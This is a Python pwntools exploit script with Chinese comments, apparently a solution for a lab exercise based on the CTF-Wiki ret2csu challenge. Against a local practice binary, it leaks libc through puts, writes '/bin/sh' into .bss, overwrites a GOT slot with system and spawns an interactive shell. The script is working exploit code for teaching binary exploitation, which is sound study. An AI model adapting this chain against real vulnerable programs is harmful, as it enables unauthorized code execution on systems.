#!/usr/bin/env python3
"""实验 07（中级）ret2csu 利用脚本 —— 纯 __libc_csu_init gadget 方案。

目标: experiments/07_advanced/01_medium_ret2csu/pwn100
      ELF64 x86-64, stripped, No PIE, NX enabled, Partial RELRO,
      导入仅 puts / read / setbuf / __libc_start_main。

题目特征 (CTF-Wiki x86 medium-rop / ret2csu):
  - 栈溢出在 sub_40068e: 缓冲区只有 0x40 字节, 却按 0xc8(200) 字节逐字节读入;
  - 二进制里没有 system、没有 "/bin/sh";
  - 也没有独立的 pop rdi; pop rsi; pop rdx gadget —— 这正是 ret2csu 的用武之地:
    用 __libc_csu_init 尾部的通用 gadget 控制 rdi/rsi/rdx 并调用任意函数指针。

__libc_csu_init 的两个通用 gadget (见 evidence/07_ret2csu_elf.txt):
  pop 组 0x40075a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
  call组 0x400740: mov rdx,r13; mov rsi,r14; mov edi,r15d;
                   call qword ptr [r12+rbx*8];
                   add rbx,1; cmp rbx,rbp; jne 0x400740;
                   add rsp,8; pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

  -> rdx=r13, rsi=r14, edi=r15d (注意是 32 位!), 调用 [r12+rbx*8]。
     令 rbx=0, rbp=1 时只调用一次, 随后 epilogue 吃掉 1+6=7 个 qword。

重要限制: edi 来自 r15d, 只能传 32 位以内的地址。libc 地址在 x86-64 上是
0x7f... 级别, 放不进 rdi —— 所以 system 的参数 ("/bin/sh") 必须放在二进制
自己的可写段 (低地址), 而 system 本身通过 [SLOT] 间接调用即可。

四阶段链 (每个 payload 必须正好 200 字节, 因为 read_loop 固定读 200 次):
  stage1: csu 调用 puts(puts@got) 泄露 libc 基地址, 返回 main
  stage2: csu 调用 read(0, 0x601060, 8), 把 "/bin/sh\\0" 写进 .bss
  stage3: csu 调用 read(0, 0x601038, 8), 把 system 地址写进 __gmon_start__@got
          (该槽位只在启动时用过, 之后无害)
  stage4: csu 调用 [0x601038] 即 system, rdi=0x601060 即 "/bin/sh"

每个阶段都要在 main 里重跑一次 (读满 200 字节), 所以 stage1-3 用 tail=p64(MAIN),
stage4 不需要 tail: execve 替换进程后返回地址不会被用到。
stage4 额外加一个 ret 用于 16 字节栈对齐 (glibc system 内部 movaps 要求)。

运行环境: WSL2 Ubuntu 24.04, glibc 2.39, pwntools 4.15.1。
运行方式: python3 exp7.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BINARY = './pwn100'
LIBC = '/lib/x86_64-linux-gnu/libc.so.6'

OFFSET = 72                  # buf -> 保存的返回地址 (0x48)
IO_LIMIT = 200               # read_loop 固定读 0xc8 字节

POP_CSU = 0x40075a           # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CALL_CSU = 0x400740          # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
RET = 0x400764               # ret (栈对齐用)

PUTS_GOT = 0x601018
READ_GOT = 0x601028
MAIN = 0x4006b8
SLOT = 0x601038              # __gmon_start__@got: 启动后不再使用, 被改写成 system
BINSH = 0x601060             # .bss 末尾 8 字节, 写入 "/bin/sh"

libc = ELF(LIBC, checksec=False)


def csu_call(r12, r13, r14, r15, tail=b'', lead=b''):
    """构造一次 csu 调用块: rdx=r13, rsi=r14, edi=r15d, call [r12+rbx*8]。"""
    block = lead
    block += p64(POP_CSU)
    block += p64(0)        # rbx = 0
    block += p64(1)        # rbp = 1 -> 只调用一次
    block += p64(r12)      # r12: 函数指针所在地址
    block += p64(r13)      # r13 -> rdx
    block += p64(r14)      # r14 -> rsi
    block += p64(r15)      # r15d -> edi
    block += p64(CALL_CSU)
    block += b'\x00' * 8 * 7   # epilogue: add rsp,8 + 6 次 pop
    block += tail
    return block


def stage(*args, **kwargs):
    """把 csu 调用块拼成恰好 200 字节的 payload。"""
    payload = b'A' * OFFSET + csu_call(*args, **kwargs)
    assert len(payload) <= IO_LIMIT, f'payload too long: {len(payload)}'
    return payload.ljust(IO_LIMIT, b'B')


def leak_libc(p):
    """stage1: csu 调用 puts(puts@got), 返回 libc 基地址。

    注意: 不能用 recvline 解析 —— 若地址字节里恰好出现 0x0a, recvline 会提前
    截断, 既算错基址又会把剩余字节错位到下一阶段的 read_loop 里。x86-64 的
    libc 地址形如 0x00007fxxxxxxxxxx, puts 遇第 7 字节的 0x00 截断, 因此固定
    打印 6 字节, 这里按 6 字节 + 换行确定性读取。
    """
    p.send(stage(PUTS_GOT, 0, 0, PUTS_GOT, tail=p64(MAIN)))
    p.recvuntil(b'bye~\n')          # read_loop 读完 200 字节后打印 bye~
    raw = p.recv(6)                 # puts 输出的 6 字节地址
    p.recv(1)                       # puts 追加的换行
    puts_addr = u64(raw.ljust(8, b'\x00'))
    base = puts_addr - libc.symbols['puts']
    log.info(f'leaked puts = {puts_addr:#x}, libc base = {base:#x}')
    return base


def exploit(p):
    """四阶段 ret2csu, 返回 libc 基地址。"""
    base = leak_libc(p)
    system = base + libc.symbols['system']
    log.info(f'system = {system:#x}')

    # stage2: read(0, BINSH, 8) -> 写入 "/bin/sh"
    p.send(stage(READ_GOT, 8, BINSH, 0, tail=p64(MAIN)))
    p.recvuntil(b'bye~\n')
    p.send(b'/bin/sh\x00')

    # stage3: read(0, SLOT, 8) -> 写入 system 地址
    p.send(stage(READ_GOT, 8, SLOT, 0, tail=p64(MAIN)))
    p.recvuntil(b'bye~\n')
    p.send(p64(system))

    # stage4: 调用 [SLOT] = system, 参数 rdi = BINSH; 额外 ret 做栈对齐
    # 72 + 8(ret) + 120(块) = 200 字节, 无需 tail: execve 后返回地址不会被用到
    p.send(stage(SLOT, 0, 0, BINSH, lead=p64(RET)))
    return base


def main():
    p = process(BINARY)
    exploit(p)
    p.interactive()


if __name__ == '__main__':
    main()
